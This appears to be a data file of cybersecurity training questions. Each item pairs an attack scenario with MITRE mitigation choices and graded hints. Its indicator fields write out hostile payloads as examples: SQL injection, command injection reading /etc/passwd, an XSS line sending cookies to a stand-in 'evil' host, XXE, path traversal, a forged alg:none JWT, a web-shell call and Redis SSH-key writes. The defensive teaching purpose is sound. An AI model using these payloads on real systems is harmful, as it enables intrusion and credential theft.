        l1: 'Students installed a fake "Free PDF" browser extension that secretly reads their logged-in web cookies.',
        l2: 'Endpoint telemetry shows users installing unapproved browser extensions requesting full tab and cookie access.',
        l3: 'Sideloaded add-ons bypass web filters; enforce software installation limits via browser extension allowlists.',
        l4: 'Unrestricted browser add-on installation delivers credential-stealing scripts inside the browser; restrict software installation to approved extensions.',
        l5: 'Web store URL blocking fails against developer-mode CRX sideloading; software installation allowlists enforce policy-level extension governance across endpoints.'
      },
      {
        id: 'P2-Q11', attackType: 'SMBv1 Guest Drop', title: 'Payload Dropped on Writable Guest Share',
        indicator: 'smbd ({ipA}): guest wrote payload.exe to \\\\lab-share\\public',
        best: 'M1022', workable: 'M1042',
        compromisedPart: 'Legitimate read-only file share availability',
        compromiseReason: 'Disabling SMB completely broke valid class downloads, whereas fixing share permissions preserves read access.',
        l1: 'A shared lab folder lets guests upload files freely, and an attacker dropped an infected executable inside.',
        l2: 'Samba logs on {ipA} show an anonymous guest writing payload.exe to a shared folder meant to be read-only for students.',
        l3: 'World-writable SMB share enables payload staging; tighten file and directory permissions so only faculty can write.',
        l4: 'Excessive ACLs on \\\\lab-share\\public permit anonymous payload delivery; restricting directory permissions preserves read access safely.',
        l5: 'Disabling smbd entirely disrupts legitimate course material distribution on {ipA}; locking share and directory ACLs to read-only for students eliminates anonymous payload drops without downtime.'
      },
      {
        id: 'P2-Q12', attackType: 'Malicious OAuth Consent', title: 'Rogue App Requests Campus Mail Read Scope',
        indicator: 'IdP log: "StudySync" requesting Mail.ReadWrite OAuth consent',
        best: 'M1017', workable: 'M1036',
        compromisedPart: 'Manual consent grant risk before policy block',
        compromiseReason: 'Account use rules flagged suspicious tokens post-grant, but untrained users kept clicking Accept.',
        l1: 'Students are getting popups asking to link a third-party "StudySync" app to their campus email with full read/write permission.',
        l2: 'Identity logs show users granting Mail.ReadWrite OAuth scopes to an unverified external app "StudySync".',
        l3: 'Illicit OAuth consent phishing bypasses passwords and MFA; train users on app permissions while tightening consent policies.',
        l4: 'Consent-grant phishing delivers persistent API access without password theft; user training reduces consent approvals alongside token audits.',
        l5: 'Because OAuth consent flows occur post-MFA, reactive account-usage alerts trigger only after mailbox access is granted unless user training addresses malicious app consent.'
      },
      {
        id: 'P2-Q13', attackType: 'Unverified ISO/LNK Archive', title: 'Trojanized .iso Archive in Helpdesk Queue',
        indicator: 'Ticket attachment: Campus_Patch.iso containing hidden .lnk',
        best: 'M1049', workable: 'M1038',
        compromisedPart: 'Helpdesk inbox attachment clutter',
        compromiseReason: 'Execution prevention stopped the script launch, yet the malicious ISO remained queued in helpdesk mail.',
        l1: 'Someone attached a fake "Campus_Patch.iso" file containing hidden shortcut traps to a support ticket.',
        l2: 'Mail gateway detected Campus_Patch.iso carrying malicious .lnk stagers targeting helpdesk technicians.',
        l3: 'Archive container delivery attempts to bypass simple exe filters; antimalware quarantines malicious ISO/LNK payloads at ingestion.',
        l4: 'Containerized ISO/LNK delivery evades naive extension blocks; endpoint/gateway antimalware inspects inside archives and quarantines threats.',
        l5: 'While execution prevention blocks the final .lnk target on hardened endpoints, gateway antimalware inspection strips containerized ISO lures before technicians mount them.'
      },
      {
        id: 'P2-Q14', attackType: 'Typosquatted Repo Mirror', title: 'Malicious apt Mirror Injected via HTTP',
        indicator: 'sources.list using plain http://mirror.campus-typo.example',
        best: 'M1045', workable: 'M1041',
        compromisedPart: 'Package authenticity if mirror itself is compromised',
        compromiseReason: 'Encrypting transport stopped wire tampering, but only GPG code signing verifies the package publisher.',
        l1: 'A lab machine is downloading software updates from an untrusted mirror without checking digital signatures.',
        l2: 'Package logs show updates pulled from an unverified repo with Apt::Get::AllowUnauthenticated set to true.',
        l3: 'Disabling GPG package verification lets rogue mirrors deliver trojanized debs; enforce cryptographic code signing.',
        l4: 'Allowing unsigned repository metadata bypasses supply-chain trust; requiring valid GPG code signing rejects tampered packages.',
        l5: 'Transport TLS alone cannot guarantee repository integrity if a mirror is typosquatted or compromised; cryptographic code signing ensures only vendor-signed packages install.'
      },
      {
        id: 'P2-Q15', attackType: 'Password-Protected Zip Lure', title: 'Encrypted Archive Evading Gateway AV',
        indicator: 'Mail: "Salary_2026.zip" (password: 1234 in body) delivered',
        best: 'M1038', workable: 'M1017',
        compromisedPart: 'Risk of user extracting untrusted file',
        compromiseReason: 'Training helps users pause, yet strict execution prevention stops any extracted payload in user temp folders.',
        l1: 'An email sent a locked ZIP file with the password written in the message so our antivirus could not peek inside.',
        l2: 'Phishing mail delivered a password-protected ZIP carrying an unsigned executable for the user to extract.',
        l3: 'Encrypted archives blind gateway AV inspection; enforce endpoint execution prevention so extracted binaries in user folders cannot run.',
        l4: 'Password-encrypted attachment delivery defeats static gateway scanning; execution allowlisting blocks untrusted extracted binaries.',
        l5: 'Because encrypted ZIP payloads hide from perimeter scanners and even cautious users occasionally extract archives, endpoint execution prevention stops unknown binaries dropped in user paths.'
      },
      {
        id: 'P2-Q16', attackType: 'Rogue Captive Portal', title: 'Evil-Twin Wi-Fi Serving Fake Update',
        indicator: 'Rogue SSID "CampusNet-Free" prompting Fake_Cert_Installer.exe',
        best: 'M1033', workable: 'M1017',
        compromisedPart: 'Uncontrolled wireless association warning',
        compromiseReason: 'User awareness warns students, yet locking down software installation stops standard laptops from installing the rogue executable.',
        l1: 'A fake "CampusNet-Free" Wi-Fi hotspot popped up in the cafeteria and asks students to install a fake update tool.',
        l2: 'Wireless monitors spotted an evil-twin SSID serving Fake_Cert_Installer.exe on captive portal redirects.',
        l3: 'Captive-portal delivery pushes trojanized installers; restrict software installation so non-admin laptops reject unapproved installers.',
        l4: 'Rogue AP captive portal tricks users into downloading rogue executables; limiting software installation blocks unauthorized binaries.',
        l5: 'Even when students connect to an evil-twin SSID before reading warnings, restricting software installation prevents unapproved captive-portal binaries from installing.'
      },
      {
        id: 'P2-Q17', attackType: 'Weaponized PDF Link', title: 'PDF Delivering Malicious Command Link',
        indicator: 'PDF object /Launch triggering external SMB payload fetch',
        best: 'M1048', workable: 'M1049',
        compromisedPart: 'Zero-day PDF parser behavior risk',
        compromiseReason: 'Antimalware catches known PDFs, whereas sandboxing the reader isolates unknown exploit objects safely.',
        l1: 'A PDF syllabus uploaded to the class board tries to launch hidden commands when opened in the reader.',
        l2: 'Uploaded PDF contains embedded /Launch and remote SMB URI actions targeting client document readers.',
        l3: 'Malicious document delivery abuses reader feature parsing; sandboxing the PDF application blocks child launches and outbound SMB.',
        l4: 'Weaponized PDF objects attempt external UNC/SMB credential leaks; application isolation and sandboxing blocks reader network/process escapes.',
        l5: 'Signature-based antimalware struggles against benign-looking PDF /Launch triggers; strict application sandboxing confines the document viewer from spawning shells or outbound SMB.'
      },
      {
        id: 'P2-Q18', attackType: 'Compromised Update Webhook', title: 'Unsigned Build Script Pulled by CI',
        indicator: 'CI runner pulling unsigned deploy.sh from modified webhook',
        best: 'M1045', workable: 'M1035',
        compromisedPart: 'Upstream repo tampering risk',
        compromiseReason: 'Restricting network access narrowed webhook sources, yet unsigned scripts from an allowed host could still execute.',
        l1: 'Our auto-deploy server downloads and runs a script whenever triggered, without checking if the script is digitally signed.',
        l2: 'Deployment logs show CI runner executing unsigned deploy.sh fetched over webhook without cryptographic verification.',
        l3: 'Unverified CI artifact delivery allows tampered script execution; enforce code signing on all automation scripts.',
        l4: 'Supply-chain webhook tampering injects unsigned shell tasks; cryptographic code signing ensures modified scripts fail validation.',
        l5: 'IP-based network allowlists on webhook triggers cannot detect tampering inside an allowed upstream repo unless cryptographic code signing validates every executed script.'
      },
      {
        id: 'P2-Q19', attackType: 'Unwanted Remote Support Tool', title: 'Phishing Prompts Install of AnyDesk',
        indicator: 'Helpdesk caller instructed staff to run unapproved RMM tool',
        best: 'M1033', workable: 'M1037',
        compromisedPart: 'Lateral RMM tool installation on endpoint',
        compromiseReason: 'Network filtering blocked default RMM relays later, but unapproved remote tools could still be installed locally.',
        l1: 'Fake IT callers are convincing staff to download commercial remote-control apps so they can take over computers.',
        l2: 'EDR flagged staff downloading unapproved remote monitoring tools after fake IT support calls.',
        l3: 'Abuse of legitimate dual-use RMM software bypasses AV; limit software installation to IT-approved tools only.',
        l4: 'Social-engineered RMM delivery relies on signed dual-use tools that evade antimalware; restrict software installation to block unapproved RMM.',
        l5: 'Because commercial RMM binaries carry valid vendor signatures, antimalware passes them and network filters lag behind new relay IPs; software installation allowlists block unauthorized RMM deployment.'
      },
      {
        id: 'P2-Q20', attackType: 'HTML Smuggling Payload', title: 'Browser Blob Downloads Malicious .hta',
        indicator: 'Email HTML attachment assembling local Blob -> drop.hta',
        best: 'M1021', workable: 'M1038',
        compromisedPart: 'HTML attachment delivery into inbox',
        compromiseReason: 'Execution prevention stopped .hta launch, yet HTML smuggling files kept reaching user mailboxes.',
        l1: 'An email HTML file quietly builds a dangerous .hta file inside the browser so security filters do not see it arrive.',
        l2: 'Gateway logs show HTML attachments using JavaScript Blob assembly to drop .hta payloads locally.',
        l3: 'HTML smuggling reconstructs payloads client-side to evade AV; restrict web-based content/HTML attachment rendering.',
        l4: 'Client-side Blob assembly bypasses perimeter file-type inspection; blocking active web content and HTML attachments stops smuggling.',
        l5: 'While execution prevention blocks the final .hta script handler, restricting active web-based content and HTML attachments eliminates client-side smuggling delivery upstream.'
      }
    ],

    // ==================== PHASE 3: EXPLOITATION (20 QUESTIONS) ====================
    3: [
      {
        id: 'P3-Q01', attackType: 'Web Parser RCE', title: 'Checksum-Verified Struts OGNL Exploit',
        indicator: 'sha256sum confirms unpatched Struts JAR + live OGNL probe',
        best: 'M1051', workable: 'M1031',
        compromisedPart: 'Underlying vulnerable framework library',
        compromiseReason: 'Inline IPS dropped known OGNL signatures, yet obfuscated parser variants remain risky until the JAR is patched.',
        l1: 'Checksums proved our web server uses an old Struts library, and hackers are sending live exploit commands right now.',
        l2: 'On-host sha256sum confirmed an unpatched Struts JAR while WAF logs show OGNL command-injection payloads hitting {host}.',
        l3: 'Confirmed framework CVE under active OGNL exploitation; IPS signatures miss obfuscations, so deploy the vendor software update immediately.',
        l4: 'Active unauthenticated RCE targets verified-vulnerable OGNL parsing; only updating the vulnerable library closes the parser flaw permanently.',
        l5: 'Inline IPS regex rules on {host} are brittle against nested OGNL encoding tricks; because local checksums already confirmed the unpatched JAR, software updates must remediate the parser.'
      },
      {
        id: 'P3-Q02', attackType: 'SQL Injection', title: 'Unsanitized Search Param Dumping Grades',
        indicator: "GET /grades?q=1' UNION SELECT user,pass FROM staff--",
        best: 'M1013', workable: 'M1031',
        compromisedPart: 'Application query logic vulnerability',
        compromiseReason: 'IPS blocked standard SQLi keywords, yet second-order or encoded SQL payloads still threaten the concatenated query.',
        l1: 'Entering special database symbols like single quotes into the grade search box lets attackers read staff passwords.',
        l2: 'App logs on {host} show UNION SELECT SQL injection payloads extracting records through /grades?q=.',
        l3: 'Dynamic SQL string concatenation allows database extraction; IPS filters miss encodings, whereas developer guidance enforces parameterized queries.',
        l4: 'Unsanitized query interpolation exposes backend tables to UNION injection; secure coding guidance mandates prepared statements.',
        l5: 'Signature-based IPS drops common SQL tokens without fixing string concatenation in {host}; parameterized queries via application developer guidance eliminate injection structurally.'
      },
      {
        id: 'P3-Q03', attackType: 'Cron Script Stager', title: 'Unsigned /tmp Script Pulling Stage-2',
        indicator: '{cron} -> python3 {tmp} decoding base64 stage-2 URL',
        best: 'M1038', workable: 'M1045',
        compromisedPart: 'Temporary directory execution permission',
        compromiseReason: 'Code signing rejects unsigned signed-policy binaries, yet Python interpreters running scripts in /tmp need noexec/execution blocks.',
        l1: 'A sneaky scheduled job runs a hidden Python script inside the /tmp folder every 5 minutes to download more malware.',
        l2: 'Monitoring caught {cron} executing an unreviewed script in {tmp} fetching base64 payloads from an external mirror.',
        l3: 'Attacker-planted script executes directly out of world-writable {tmp}; enforce execution prevention (noexec/allowlisting) to block /tmp staging.',
        l4: 'Interpreter abuse executes unapproved payloads from temporary storage; execution prevention policies block scripts outside trusted paths.',
        l5: 'Code-signing enforcement for native ELF binaries often overlooks interpreted Python scripts in {tmp}; strict execution prevention (noexec + path allowlisting) stops stager execution.'
      },
      {
        id: 'P3-Q04', attackType: 'OS Command Injection', title: 'Web Ping Diagnostic Executes Shell Ops',
        indicator: 'POST /diag/ping host=127.0.0.1;cat+/etc/passwd',
        best: 'M1013', workable: 'M1048',
        compromisedPart: 'Unsanitized shell invocation inside sandbox',
        compromiseReason: 'Sandboxing limited host damage, yet the unvalidated semicolon input still spawned unintended commands inside the container.',
        l1: 'The website network-test tool passes whatever IP you type straight into a system command, letting attackers run extra commands with ";".',
        l2: 'Logs on {host} show POST /diag/ping injecting ";cat /etc/passwd" into an underlying shell call.',
        l3: 'Shell metacharacters execute because user input reaches system(); sandboxing limits blast radius, while developer guidance removes shell invocation.',
        l4: 'Command injection inside the diagnostic endpoint abuses raw shell spawning; secure coding guidance replaces shell calls with safe native APIs.',
        l5: 'Container sandboxing contains lateral host damage on {host}, yet the flawed shell interpolation remains exploitable for internal probing until developer guidance eliminates system() calls.'
      },
      {
        id: 'P3-Q05', attackType: 'Stored XSS Session Theft', title: 'Forum Post Stealing Admin Cookies',
        indicator: 'Forum reply injects <script>fetch(evil+"?"+document.cookie)</script>',
        best: 'M1013', workable: 'M1054',
        compromisedPart: 'DOM injection & non-cookie token access',
        compromiseReason: 'Setting HttpOnly flags protected cookies, yet injected JavaScript could still perform authenticated actions in the DOM.',
        l1: 'A student posted hidden JavaScript inside a forum comment that steals instructor login cookies when viewed.',
        l2: 'Moderation logs show stored <script> payloads on the class forum exfiltrating session context on admin page views.',
        l3: 'Unescaped HTML rendering triggers stored XSS; HttpOnly cookies help, while developer guidance enforces contextual output encoding.',
        l4: 'Stored XSS executes privileged actions in admin browsers; application developer guidance mandates strict output encoding and safe DOM APIs.',
        l5: 'Hardening Set-Cookie flags via software configuration protects raw cookie reads, yet XSS payloads executing in the admin DOM still forge authenticated requests unless developer guidance encodes output.'
      },
      {
        id: 'P3-Q06', attackType: 'XXE File Disclosure', title: 'XML Lab Grader Reads Local Configs',
        indicator: 'POST /submit.xml: <!ENTITY xxe SYSTEM "file:///etc/passwd">',
        best: 'M1054', workable: 'M1048',
        compromisedPart: 'Container-local file disclosure risk',
        compromiseReason: 'Sandboxing confined reads to the container, yet the XML parser still evaluated external DTD entities.',
        l1: 'Uploading a crafted XML homework file tricks the auto-grader into reading and printing private files from the server.',
        l2: 'Grader logs on {host} show XML submissions declaring external SYSTEM entities reading local files.',
        l3: 'Default XML parser resolves external DTDs (XXE); sandboxing limits scope, while software configuration disables external entity parsing.',
        l4: 'External entity expansion exploits permissive XML parser defaults; hardening parser software configuration blocks DTD resolution completely.',
        l5: 'While application sandboxing restricts XXE reads on {host} to the container filesystem, disabling external DTD resolution in XML parser software configuration closes the exploit directly.'
      },
      {
        id: 'P3-Q07', attackType: 'Memory Corruption / BOF', title: 'Legacy C Grader Binary Heap Overflow',
        indicator: 'dmesg: grader_bin segfault + NOP sled attempt on stack/heap',
        best: 'M1050', workable: 'M1013',
        compromisedPart: 'Immediate runtime vulnerability prior to rewrite',
        compromiseReason: 'Rewriting legacy C code takes weeks, leaving unhardened memory layouts exposed in the meantime.',
        l1: 'Sending oversized homework inputs crashes an old C grading program and tries to hijack its memory to run attack code.',
        l2: 'Kernel logs show repeated heap-overflow crashes and shellcode probes against legacy C binary grader_bin.',
        l3: 'Compiled legacy binary lacks stack/heap defenses; enable OS/compiler exploit protection (ASLR, DEP, CFG) immediately while planning code fixes.',
        l4: 'Memory corruption probes target predictable memory regions in legacy C executables; exploit protection breaks shellcode control flow.',
        l5: 'Long-term C refactoring via developer guidance cannot ship instantaneously during exams; enabling ASLR, NX/DEP, and CFI via exploit protection breaks deterministic memory hijacking now.'
      },
      {
        id: 'P3-Q08', attackType: 'LD_PRELOAD Hijack', title: 'Malicious Shared Library Preloaded in Service',
        indicator: 'env: LD_PRELOAD=/tmp/hook.so injected before helper binary',
        best: 'M1044', workable: 'M1039',
        compromisedPart: 'Alternate rpath library search vector',
        compromiseReason: 'Cleaning environment variables cleared LD_PRELOAD, yet permissive library search paths remained unhardened.',
        l1: 'An attacker tricked a server tool into loading a fake shared library (/tmp/hook.so) instead of the real system library.',
        l2: 'Audit logs show a worker process loading an untrusted shared object from /tmp via dynamic linker hijacking.',
        l3: 'Unrestricted dynamic library loading lets attackers hook process calls; restrict library loading to signed system directories.',
        l4: 'Dynamic linker abuse injects /tmp/hook.so into privileged worker execution; restricting library loading enforces trusted system paths.',
        l5: 'Sanitizing specific environment variables misses rpath/ld.so.conf hijacking avenues; restricting library loading locks the dynamic linker strictly to verified system directories.'
      },
      {
        id: 'P3-Q09', attackType: 'SSRF Internal Pivot', title: 'Webhook Tester Probing Internal Redis',
        indicator: 'worker SSRF -> http://127.0.0.1:6379/ SLAVEOF probe',
        best: 'M1048', workable: 'M1037',
        compromisedPart: 'Loopback service reachability from app process',
        compromiseReason: 'Network filters stopped external subnet SSRF, yet loopback 127.0.0.1 calls inside the same host remained reachable.',
        l1: 'The website webhook tester can be tricked into talking to internal Redis databases running on localhost (127.0.0.1:6379).',
        l2: 'Logs on {host} show outbound webhook workers hitting 127.0.0.1:6379 to inject Redis commands via SSRF.',
        l3: 'Host-local loopback SSRF bypasses perimeter firewalls; isolate and sandbox the webhook worker in its own network namespace.',
        l4: 'Loopback SSRF abuses shared host networking to reach local Redis sockets; application sandboxing isolates worker network namespaces.',
        l5: 'Edge network filtering fails to intercept 127.0.0.1 loopback traffic generated on {host}; network-namespaced application sandboxing prevents the worker from touching host-local services.'
      },
      {
        id: 'P3-Q10', attackType: 'Path Traversal', title: 'Download Endpoint Accepts ../../ Secrets',
        indicator: 'GET /files?name=../../../../etc/campusnet/db.key -> 200 OK',
        best: 'M1013', workable: 'M1022',
        compromisedPart: 'Webroot-accessible file leakage risk',
        compromiseReason: 'Restricting OS file permissions protected /etc/campusnet/db.key, yet traversal still read files owned by the web user.',
        l1: 'Adding "../" dots to the file-download URL lets attackers walk out of the homework folder and read server secret keys.',
        l2: 'Access logs show /files?name=../../../../etc/campusnet/db.key returning HTTP 200.',
        l3: 'Unvalidated path concatenation exposes local files; OS permissions shield root secrets, while developer guidance canonicalizes and jails file paths.',
        l4: 'Directory traversal bypasses intended download roots; application developer guidance enforces path canonicalization against a base prefix.',
        l5: 'Restricting root file permissions prevents reading system keys, yet www-data-owned app configs remain exposed to ../ traversal until developer guidance enforces canonical path validation.'
      },
      {
        id: 'P3-Q11', attackType: 'JWT Signature Bypass', title: 'Token Accepted with alg:none Header',
        indicator: 'Bearer header decoded: {"alg":"none","role":"admin"} accepted',
        best: 'M1013', workable: 'M1051',
        compromisedPart: 'Custom auth validation logic bug',
        compromiseReason: 'Updating the JWT library added safer defaults, yet custom app code still skipped strict algorithm pinning.',
        l1: 'Attackers edited their login token to say "alg: none" and "role: admin", and the server accepted it without checking any signature.',
        l2: 'API telemetry shows forged JWTs using {"alg":"none"} gaining admin access on {host}.',
        l3: 'Token verification logic trusts client-supplied algorithm headers; developer guidance must pin allowed asymmetric algorithms explicitly.',
        l4: 'JWT verification flaw accepts unsigned tokens when alg=none is specified; secure coding guidance enforces strict server-side algorithm allowlists.',
        l5: 'Library updates alone may preserve backwards-compatible verify() signatures unless application developer guidance explicitly pins expected signing algorithms server-side.'
      },
      {
        id: 'P3-Q12', attackType: 'Server-Side Template Injection', title: 'Flask Grader Evaluates {{7*7}} Input',
        indicator: 'POST /preview name="{{config.__class__.__init__.__globals__}}"',
        best: 'M1013', workable: 'M1048',
        compromisedPart: 'Template context secret exposure inside sandbox',
        compromiseReason: 'Sandboxing contained host commands, yet SSTI still dumped Python app config secrets in memory.',
        l1: 'Typing math tags like {{7*7}} into the badge preview box makes the server run Python code directly.',
        l2: 'Logs on {host} show Jinja2 template injection probes accessing Python globals through /preview.',
        l3: 'Passing user strings directly to render_template_string enables RCE; sandboxing limits OS impact, while developer guidance uses static templates.',
        l4: 'SSTI evaluates untrusted expressions inside Jinja2; secure coding guidance separates template markup from user data parameters.',
        l5: 'Process sandboxing caps post-RCE OS impact on {host}, yet SSTI still reads in-memory Flask SECRET_KEY configs until developer guidance removes dynamic template string compilation.'
      },
      {
        id: 'P3-Q13', attackType: 'Kernel ABI False Positive', title: 'Nightly Scanner Flags Patched 5.15 Kernel',
        indicator: 'uname -r 5.15.0 · apt-cache policy & USN show patched ABI',
        best: 'M1047', workable: 'M1055',
        compromisedPart: 'Compliance verification record gap',
        compromiseReason: 'Closing silently skipped documenting the USN security tracker evidence for auditors.',
        isFalsePositive: true,
        l1: 'A compliance check warned about a kernel bug from uname -r, even though Ubuntu already installed the fixed update.',
        l2: 'Triage script alerted on kernel 5.15.0 CVE, while apt-cache policy and USN advisories show the patched ABI is running.',
        l3: 'Naive uname -r string matching caused a false-positive escalation alert; audit package policy and advisories instead of rebooting exams.',
        l4: 'Compliance heuristics misread distro kernel ABI backports; auditing apt-cache and USN metadata confirms remediation without exam disruption.',
        l5: 'Because live exam servers cannot tolerate needless kernel reboots, auditing apt-cache policy against Ubuntu USN advisories resolves the uname -r mismatch cleanly with a verifiable compliance record.'
      },
      {
        id: 'P3-Q14', attackType: 'PowerShell / Bash Obfuscation', title: 'Encoded One-Liner Spawned by Web Worker',
        indicator: 'EDR: nginx -> bash -c "echo aWQg... | base64 -d | sh"',
        best: 'M1040', workable: 'M1038',
        compromisedPart: 'Living-off-the-land interpreter invocation',
        compromiseReason: 'Static execution blocks allowed built-in bash, whereas behavioral EDR halts suspicious web-worker-to-shell chains.',
        l1: 'Our web server program suddenly started running hidden base64 shell commands on the host.',
        l2: 'Process tree telemetry shows nginx spawning bash with base64-decoded command pipelines on {host}.',
        l3: 'Anomalous web-to-shell behavior indicates active exploitation; behavioral endpoint prevention kills suspicious parent-child chains immediately.',
        l4: 'Living-off-the-land interpreter chaining abuses signed system bash; behavioral endpoint detection halts web-worker shell spawning.',
        l5: 'Binary execution allowlists permit legitimate system bash; behavioral endpoint prevention on {host} detects and terminates anomalous nginx-to-encoded-shell execution chains.'
      },
      {
        id: 'P3-Q15', attackType: 'Symlink Race Condition', title: 'Predictable /tmp File Overwritten via Symlink',
        indicator: 'worker writes /tmp/export.csv -> symlinked to /etc/cron.d/pwn',
        best: 'M1028', workable: 'M1013',
        compromisedPart: 'Delayed code rollout leaving race open',
        compromiseReason: 'App code fixes require QA, whereas OS sysctl protected_symlinks stops /tmp symlink attacks across all tools immediately.',
        l1: 'A server script saves temp files to a predictable name in /tmp, and a student linked it to a system file to overwrite it.',
        l2: 'Audit logs show local users planting symlinks in /tmp to hijack root file writes during nightly exports.',
        l3: 'Sticky-bit /tmp symlink race risks privileged file corruption; enable OS fs.protected_symlinks=1 configuration immediately.',
        l4: 'Predictable temporary file writes enable TOCTOU symlink hijacking; hardening OS configuration (protected_symlinks) blocks following untrusted links.',
        l5: 'While developer guidance fixes individual scripts over time, enabling fs.protected_symlinks=1 via OS configuration protects every privileged process sharing /tmp on {host} immediately.'
      },
      {
        id: 'P3-Q16', attackType: 'Office Macro Child Shell', title: 'Word Document Spawning PowerShell Downloader',
        indicator: 'EDR: WINWORD.EXE -> cmd.exe -> powershell -enc ...',
        best: 'M1040', workable: 'M1045',
        compromisedPart: 'Unsigned vs. obfuscated macro gap',
        compromiseReason: 'Macro signing policies took effect after restart, whereas behavioral EDR stopped the live shell chain right away.',
        l1: 'A faculty computer opened a Word document that immediately tried to launch PowerShell to download malware.',
        l2: 'Endpoint telemetry recorded WINWORD.EXE spawning cmd.exe and encoded PowerShell downloaders.',
        l3: 'Active macro exploit chain is spawning command interpreters; behavioral endpoint prevention terminates Office child-process spawning.',
        l4: 'Macro payload exploits Office process trust to invoke PowerShell; behavioral endpoint prevention blocks Office-to-interpreter execution.',
        l5: 'Code-signing enforcement governs future macro loads, whereas live WINWORD-to-PowerShell process trees require immediate behavioral endpoint prevention.'
      },
      {
        id: 'P3-Q17', attackType: 'Deserialization RCE', title: 'Untrusted Java Object Stream Exploited',
        indicator: 'RMI port 1099 receiving Gadget chain payload on {host}',
        best: 'M1051', workable: 'M1048',
        compromisedPart: 'Unpatched gadget class still reachable inside sandbox',
        compromiseReason: 'Sandboxing contained host impact, yet the vulnerable serialized RMI endpoint remained exploitable inside the service.',
        l1: 'An old Java service accepts serialized objects over port 1099, and attackers sent a crafted gadget chain to run commands.',
        l2: 'Logs on {host} show CommonsCollections deserialization gadget chains hitting Java RMI port 1099.',
        l3: 'Vulnerable deserialization gadget classes remain active in outdated libraries; update software to patched releases.',
        l4: 'Java RMI deserialization exploits legacy gadget chains in unpatched dependencies; applying vendor software updates removes vulnerable classes.',
        l5: 'Process sandboxing caps container breakout risk on {host}, yet the exposed RMI service remains crashable/exploitable until outdated gadget libraries are updated.'
      },
      {
        id: 'P3-Q18', attackType: 'CI Runner Script Tampering', title: 'Fork PR Executes Secrets-Dumping Workflow',
        indicator: 'GitHub runner executing untrusted PR build script accessing env',
        best: 'M1048', workable: 'M1043',
        compromisedPart: 'Shared runner host state persistence',
        compromiseReason: 'Credential protection hid deploy secrets, yet untrusted PR code still ran directly on the shared persistent VM.',
        l1: 'An outside pull request ran a custom build script on our shared CI server to poke at environment variables.',
        l2: 'CI logs show an unreviewed fork PR executing arbitrary build steps on a persistent shared runner VM.',
        l3: 'Untrusted PR workflows run on shared non-isolated runners; isolate and sandbox CI jobs into ephemeral containers.',
        l4: 'Fork PR execution shares host state across builds; application isolation and sandboxing enforces ephemeral unprivileged containers.',
        l5: 'Even when deploy secrets are scrubbed via credential protection, running untrusted PR workflows on persistent shared runners risks cross-build contamination without ephemeral sandboxing.'
      },
      {
        id: 'P3-Q19', attackType: 'Web-Shell Already Dropped', title: 'Hidden .php Backdoor Active in /uploads',
        indicator: 'GET /uploads/thumb_99.php?cmd=id -> uid=33(www-data)',
        best: 'M1049', workable: 'M1031',
        compromisedPart: 'Backdoor script remains on disk',
        compromiseReason: 'IPS dropped ?cmd= queries, yet the PHP backdoor file stayed inside /uploads ready for POST body commands.',
        l1: 'Hackers already uploaded a hidden PHP backdoor file (/uploads/thumb_99.php) and are running commands through it.',
        l2: 'Access logs on {host} show active GET/POST requests executing shell commands via /uploads/thumb_99.php.',
        l3: 'Active web-shell malware resides in /uploads; IPS catches simple URL params, while antimalware quarantines the malicious PHP file on disk.',
        l4: 'Persisted web-shell backdoor serves remote commands from writable upload paths; antimalware scanning detects and quarantines the payload.',
        l5: 'Inline IPS regex rules on ?cmd= query strings miss POST-body or header-obfuscated invocations of /uploads/thumb_99.php on {host}; endpoint antimalware must quarantine the artifact from disk.'
      },
      {
        id: 'P3-Q20', attackType: 'Unauthenticated Redis Write', title: 'Exposed Redis 6379 Writing SSH Keys',
        indicator: 'redis: CONFIG SET dir /root/.ssh invoked from {ipB}',
        best: 'M1035', workable: 'M1054',
        compromisedPart: 'Unneeded network reachability to Redis port',
        compromiseReason: 'Adding a Redis password helped, yet binding 0.0.0.0:6379 still exposed the daemon to brute-force on the LAN.',
        l1: 'A Redis cache server is open on the network without protection, and someone tried to make it write SSH login keys.',
        l2: 'Telemetry shows {ipB} issuing CONFIG SET dir /root/.ssh to an unauthenticated Redis instance on {host}:6379.',
        l3: 'In-memory cache exposed on 0.0.0.0:6379 permits remote config abuse; limit network access to localhost or app subnets only.',
        l4: 'Unrestricted network exposure of Redis 6379 enables SSH key overwrite attacks; restrict network access strictly to trusted app hosts.',
        l5: 'Enabling AUTH in Redis software configuration without restricting network bind/ACL access leaves {host}:6379 open to high-speed LAN password guessing and DoS.'
      }
    ],

    // ==================== PHASE 4: PRIVILEGE ESCALATION (20 QUESTIONS) ====================
    4: [
      {
        id: 'P4-Q01', attackType: 'Sudo NOPASSWD Escape', title: 'Intern Account Escapes via Sudo Editor',
        indicator: 'auditd: {user} -> sudo {sudoEditor} -> uid=0(root) bash',
        best: 'M1026', workable: 'M1018',
        compromisedPart: 'Lab intern workflow disruption',
        compromiseReason: 'Disabling the active intern account stopped escalation, but broke approved office-hours lab duties.',
        l1: 'An intern account ({user}) still needs regular access, but a sudo rule lets it run {sudoEditor} as root without a password and open a root shell.',
        l2: 'Auditd logged {user} escalating to uid=0 via NOPASSWD sudo {sudoEditor}; deleting the active intern account is not approved.',
        l3: 'Over-broad sudoers policy allows shell escapes from standard binaries; prune wildcard sudo rules via privileged account management.',
        l4: 'GTFOBins-style shell escape exploits NOPASSWD elevation on {sudoEditor}; privileged account management strips unsafe sudo entries without deleting {user}.',
        l5: 'Deprovisioning {user} violates operational continuity for lab support, and binary file bits are normal; privileged account management must revoke NOPASSWD elevation on shell-capable utilities.'
      },
      {
        id: 'P4-Q02', attackType: 'World-Writable Service Config', title: 'Root Systemd Unit Reads 0666 Config',
        indicator: '{cfg} (-rw-rw-rw-) parsed by root systemd service',
        best: 'M1022', workable: 'M1045',
        compromisedPart: 'Writable config integrity on disk',
        compromiseReason: 'Signing the daemon binary did not stop local students from editing the unsigned mutable text file {cfg}.',
        l1: 'A root background service reads its settings from {cfg}, and right now any student can edit that file to run root commands.',
        l2: 'Audit checks show unprivileged users appending ExecStart flags to {cfg} (chmod 666) while the daemon binary itself is unmodified.',
        l3: 'World-writable config parsed by root enables local privilege escalation; tighten file and directory permissions to chmod 600 root.',
        l4: 'Overly permissive POSIX ACLs on {cfg} let non-root shells inject privileged unit parameters; restrict file permissions immediately.',
        l5: 'Code-signing the compiled service binary fails when runtime parameters are parsed from mutable world-writable {cfg}; restricting POSIX permissions to 0600 root eliminates unprivileged tampering.'
      },
      {
        id: 'P4-Q03', attackType: 'Rogue Systemd Persistence', title: 'Hidden Systemd Timer Re-Spawns Beacon',
        indicator: '/etc/systemd/system/telemetry-helper.timer -> /var/tmp/.beacon',
